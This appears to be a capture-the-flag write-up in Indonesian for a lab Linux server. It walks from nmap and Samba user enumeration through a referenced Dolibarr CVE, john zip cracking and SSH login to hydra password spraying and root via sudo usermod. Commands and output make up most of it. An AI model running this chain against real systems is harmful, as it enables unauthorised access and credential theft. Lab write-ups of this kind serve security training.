# Writeup

```
nmap -sC -sV IP -Pn
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-15 00:00 EDT
Nmap scan report for 10.10.188.27 (10.10.188.27)
Host is up (0.39s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 e3:dd:54:43:07:b1:50:d4:a1:35:2a:8a:33:17:20:a7 (RSA)
|   256 7e:ec:8d:57:7d:93:48:ae:a6:ee:d7:47:c3:3e:30:e1 (ECDSA)
|_  256 a9:3a:c2:94:31:54:cc:55:e3:36:e3:c1:fa:7d:df:33 (ED25519)
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Login @ 16.0.4
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-time: 
|   date: 2024-08-15T04:01:30
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: SERVER, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 65.20 seconds
```

## Initial Access
```
$ enum4linux -U IP
[...SNIP...]

user:[angilaangina] rid:[0x3e8]
user:[nina] rid:[0x3ea]
user:[bambang] rid:[0x3e9]
```

Pada port 80 terdapat CVE (https://huntr.com/bounties/d6cb06dc-5d10-4197-8f89-847c3203d953) yang membutuhkan username dan password. Gunakan username `angilaangina:angilaangina` untuk melakukan exploit

Pada menu `About Dolibarr` terdapat path yang digunakan untuk menyimpan dokumen `Data files directory: /var/lib/dolibarr/documents`.

Kunjingi location `/var/lib/dolibarr/documents` dan akan menemukan file zip

Lakukan crack dengan john
```
$ john out --wordlist=/usr/share/wordlists/rockyou.txt
$ john out --show
6cadd9d3337b503f9882a1ec8f746a05.zip/credentials.txt:akuanakindonesia:credentials.txt:6cadd9d3337b503f9882a1ec8f746a05.zip::6cadd9d3337b503f9882a1ec8f746a05.zip

$ unzip 6cadd9d3337b503f9882a1ec8f746a05.zip

$ cat credentials.txt 
Berikut adalah kredensial untuk login ke server SSH:

Username: musaceous
Password: mUs4c30u!s 
```

Login ke SSH menggunakan credential yang ditemukan `musaceous:mUs4c30u!s`
```
$ ls -la
[...SNIP...]
-rw-rw-r-- 1 musaceous musaceous 123952 Aug 14 14:46 Password_manager.pdf

$ sudo -l
Matching Defaults entries for musaceous on server:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User musaceous may run the following commands on server:
    (ALL) NOPASSWD: /usr/sbin/usermod

$ ls /home/
bambang
musaceous
ubuntu
```

Pada file PDF tersebut terdapat kumpulan password

## Privilege Escalation 

Kumpulkan semua username dan password yang dimiliki lalu spray menggunakan hydra
```
$ hydra -L users.txt -P passwords.txt ssh://IP
[...SNIP...]
[DATA] attacking ssh://IP:22/
[22][ssh] host: IP   login: bambang   password: glq0t9jk1xlftqlr

```

Berhasil menemukan password yang valid untuk username. Dikarenakan musaceous memiliki permission sudo usermod, lakukan perubahan shell pada user `bambang`
```
$ cat /etc/passwd | grep 'bambang'
bambang:x:1002:1002::/home/bambang:/sbin/nologin

$ sudo usermod -s /bin/bash bambang
$ su bambang
Password: glq0t9jk1xlftqlr

python3 -c 'import pty; pty.spawn("/bin/bash")'
$ sudo su
[sudo] password for bambang: glq0t9jk1xlftqlr

# whoami
# id
uid=0(root) gid=0(root) groups=0(root)
```

